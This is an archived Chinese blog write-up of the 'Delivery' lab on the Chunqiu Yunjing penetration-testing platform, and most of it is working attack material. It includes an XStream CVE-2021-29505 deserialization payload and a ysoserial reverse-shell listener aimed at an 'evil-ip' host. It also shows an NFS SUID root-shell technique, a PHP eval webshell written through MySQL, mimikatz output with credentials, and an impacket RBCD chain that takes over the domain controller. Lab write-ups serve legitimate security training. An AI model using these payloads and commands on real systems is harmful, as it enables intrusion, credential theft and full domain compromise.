---
title: 渗透记录：春秋云镜 Delivery
author: nvme0n1p
blog_name: 溴化锂的笔记本
blog_url: https://nvme0n1p.dev/
source_url: https://nvme0n1p.dev/posts/pentesting-delivery
published_at: '2025-05-04'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- 技术
- 题解
summary: 云瘾犯了.jpg
license: 版权归原作者所有
content_hash: sha256:3644949ea542b7d2b7ed281c11ab03da8b70dbe971bb73da251b2380737837a8
---

> **原文标题**：渗透记录：春秋云镜 Delivery
> **作者 / 博客**：nvme0n1p（[溴化锂的笔记本](https://nvme0n1p.dev/)）
> **原文链接**：<https://nvme0n1p.dev/posts/pentesting-delivery>
> **发布日期**：2025-05-04 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

### 公网

![](./images/01.webp)

21可以登录，有个pom.xml，可以看到xstream。

[vulhub/xstream/CVE-2021-29505/README.zh-cn.md at master · vulhub/vulhub](https://github.com/vulhub/vulhub/blob/master/xstream/CVE-2021-29505/README.zh-cn.md)

Pre-Built Vulnerable Environments Based on Docker-Compose - vulhub/vulhub

照着打，开监听，开yso rmi服务。设置弹shell。

```bash
java -cp ysoserial-all.jar ysoserial.exploit.JRMPListener 1099 CommonsCollections6 "bash -c {echo,xxx}|{base64,-d}|{bash,-i}"
```

```bash
pwncat-cs -lp 11456
```

然后打一个poc上去就行。

```xml
<java.util.PriorityQueue serialization='custom'>
    <unserializable-parents/>
    <java.util.PriorityQueue>
        <default>
            <size>2</size>
        </default>
        <int>3</int>
        <javax.naming.ldap.Rdn_-RdnEntry>
            <type>12345</type>
            <value class='com.sun.org.apache.xpath.internal.objects.XString'>
                <m__obj class='string'>com.sun.xml.internal.ws.api.message.Packet@2002fc1d Content</m__obj>
            </value>
        </javax.naming.ldap.Rdn_-RdnEntry>
        <javax.naming.ldap.Rdn_-RdnEntry>
            <type>12345</type>
            <value class='com.sun.xml.internal.ws.api.message.Packet' serialization='custom'>
                <message class='com.sun.xml.internal.ws.message.saaj.SAAJMessage'>
                    <parsedMessage>true</parsedMessage>
                    <soapVersion>SOAP_11</soapVersion>
                    <bodyParts/>
                    <sm class='com.sun.xml.internal.messaging.saaj.soap.ver1_1.Message1_1Impl'>
                        <attachmentsInitialized>false</attachmentsInitialized>
                        <nullIter class='com.sun.org.apache.xml.internal.security.keys.storage.implementations.KeyStoreResolver$KeyStoreIterator'>
                            <aliases class='com.sun.jndi.toolkit.dir.LazySearchEnumerationImpl'>
                                <candidates class='com.sun.jndi.rmi.registry.BindingEnumeration'>
                                    <names>
                                        <string>aa</string>
                                        <string>aa</string>
                                    </names>
                                    <ctx>
                                        <environment/>
                                        <registry class='sun.rmi.registry.RegistryImpl_Stub' serialization='custom'>
                                            <java.rmi.server.RemoteObject>
                                                <string>UnicastRef</string>
                                                <string>evil-ip</string>
                                                <int>1099</int>
                                                <long>0</long>
                                                <int>0</int>
                                                <long>0</long>
                                                <short>0</short>
                                                <boolean>false</boolean>
                                            </java.rmi.server.RemoteObject>
                                        </registry>
                                        <host>evil-ip</host>
                                        <port>1099</port>
                                    </ctx>
                                </candidates>
                            </aliases>
                        </nullIter>
                    </sm>
                </message>
            </value>
        </javax.naming.ldap.Rdn_-RdnEntry>
    </java.util.PriorityQueue>
</java.util.PriorityQueue>
```

![](./images/02.webp)

上去就是root权限，第一个flag拿下。

![](./images/03.webp)

然后传点东西上去。

stowaway搭内网。

### 信息搜集

```
172.22.13.6  WIN-DC
172.22.13.14 公网（入口）
172.22.13.28 WIN-HAUWOLAO 80（OA办公平台）/8080 (Nothing here) mysql:root:123456
172.22.13.57 CentOS
```

### 172.22.13.57（flag02）

这台开了个2049,好像是nfs，结合题目提示

直接挂载。

在可以出网的这台机器上装

```bash
sudo sed -i 's/archive.ubuntu.com/mirrors.aliyun.com/g' /etc/apt/sources.list
sudo apt-get update
apt-get install nfs-common -y
```

于是连接后是nfs提权。

[xz.aliyun.com](https://xz.aliyun.com/news/11110#toc-12)

只需要创建一个带suid权限的文件，传上去之后他也是有这个权限的。

1. 写ssh密钥
2. 传一个带suid权限的文件，
3. ssh连上后运行就有root权限了

```bash
cd /
mkdir temp
mount -t nfs 172.22.13.57:/ ./temp -o nolock
```

```bash
ssh-keygen -t rsa -b 4096
cd /temp/home/joyce/
mkdir .ssh
cat /root/.ssh/id_rsa.pub >> /temp/home/joyce/.ssh/authorized_keys
ssh  -i /root/.ssh/id_rsa [email protected]
```

```bash
cat << EOF >> 1.c
#include<unistd.h>
void main()
{
        setuid(0);
        setgid(0);
        system("bash");
}
EOF
gcc 1.c
chmod u+s ./a.out
```

![](./images/04.webp)

![](./images/05.webp)

这里还能找到一个密码。

### 172.22.13.28（flag03）

mysql弱口令。

navicat连上看变量，知道是`phpstudy`配置的。

写马连antsword拿到flag

```bash
select "<?php eval($_POST[1]);?>" into outfile "C:/phpstudy_pro/WWW/1.php";
```

![](./images/06.webp)

这个进去就是system权限了。上面有个密码也是这台上的账号。用bloodhound可以收集信息。

```bash
 proxychains4 bloodhound-python -u zhangwen -p 'QT62f3gBhK1' -d xiaorang.lab -c all -ns 172.22.13.6 --zip --dns-tcp
```

于是找到本机上还有一个chenlei，权限似乎高一点。

![](./images/07.webp)

mimikatz传上去拿密码。

```bash
Authentication Id : 0 ; 219475 (00000000:00035953)
Session           : Service from 0
User Name         : chenglei
Domain            : XIAORANG
Logon Server      : WIN-DC
Logon Time        : 2023/10/4 16:46:14
SID               : S-1-5-21-3269458654-3569381900-10559451-1105
	msv :
	 [00000003] Primary
	 * Username : chenglei
	 * Domain   : XIAORANG
	 * NTLM     : 0c00801c30594a1b8eaa889d237c5382
	 * SHA1     : e8848f8a454e08957ec9814b9709129b7101fad7
	 * DPAPI    : 89b179dc738db098372c365602b7b0f4
	tspkg :
	wdigest :
	 * Username : chenglei
	 * Domain   : XIAORANG
	 * Password : (null)
	kerberos :
	 * Username : chenglei
	 * Domain   : XIAORANG.LAB
	 * Password : Xt61f3LBhg1
	ssp :
	credman :
```

### DC(flag04)

方法挺多的，这里用RBCD

```bash
proxychains4 -q addcomputer.py xiaorang.lab/chenglei:'Xt61f3LBhg1' -dc-ip 172.22.13.6 -dc-host xiaorang.lab -computer-name 'HACK$' -computer-pass 'qwer1234!'
proxychains4 -q rbcd.py xiaorang.lab/chenglei:'Xt61f3LBhg1' -dc-ip 172.22.13.6 -action write -delegate-to 'WIN-DC$' -delegate-from 'HACK$'
proxychains4 -q getST.py xiaorang.lab/'HACK$':'qwer1234!' -spn cifs/WIN-DC.xiaorang.lab -impersonate Administrator -dc-ip 172.22.13.6
export KRB5CCNAME=Administrator@[email protected]
proxychains4 -q psexec.py [email protected] -k -no-pass -dc-ip 172.22.13.6
```

![](./images/08.webp)

> 🥲

> 2小时36分钟25秒
